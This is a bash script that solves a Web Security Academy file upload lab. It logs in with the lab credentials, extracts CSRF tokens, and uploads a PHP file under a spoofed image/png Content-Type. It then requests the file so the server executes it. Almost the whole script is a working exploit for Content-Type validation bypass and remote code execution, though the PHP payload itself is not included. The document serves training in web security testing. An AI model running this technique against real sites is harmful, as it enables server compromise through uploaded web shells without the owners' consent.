#! /usr/bin/env bash

# Web Security Academy / Server-side vulnerabilities / File upload vulnerabilities
set -euo pipefail

base_url="https://0a35006603f091eb8262a69d00690022.web-security-academy.net"
login_url="$base_url/login"
upload_url="$base_url/my-account/avatar"
avatar_url="$base_url/files/avatars/fake-avatar.php"
cookie_file=$(mktemp)

# Get the csrf token
get_csrf() {
  local src="${1:--}" # if no arg, read from stdin, ":-" means to use the fallback value
  local result=$(xmllint --html --xpath 'string(//input[@name="csrf"]/@value)' "$src" 2>/dev/null)
  echo "$result"
  echo "using csrf token:$result" >&2
}

login() {
  local csrf_token=$(curl -sS -L -b "$cookie_file" -c "$cookie_file" $login_url | get_csrf)
  result=$(curl -sS -L \
            -b "$cookie_file" -c "$cookie_file" \
            -d "csrf=$csrf_token&username=wiener&password=peter" "$login_url"
          )
  echo "$result"
}

# You can instruct curl what Content-Type to use in the Content-Disposition by using "type="
upload() {
  local csrf_token=$(login | get_csrf)
  echo "uploading..."
  result=$(curl -sS -i -L -X POST -b "$cookie_file" -c "$cookie_file" \
  -F "user=wiener" \
  -F "csrf=$csrf_token" \
  -F "avatar=@fake-avatar.php;type=image/png" \
  "$upload_url"
 )

  echo "done"
  echo "$result"
}

get() {
  curl -sS -i -L -b $cookie_file "$avatar_url"
}

upload
get
rm -f "$cookie_file"
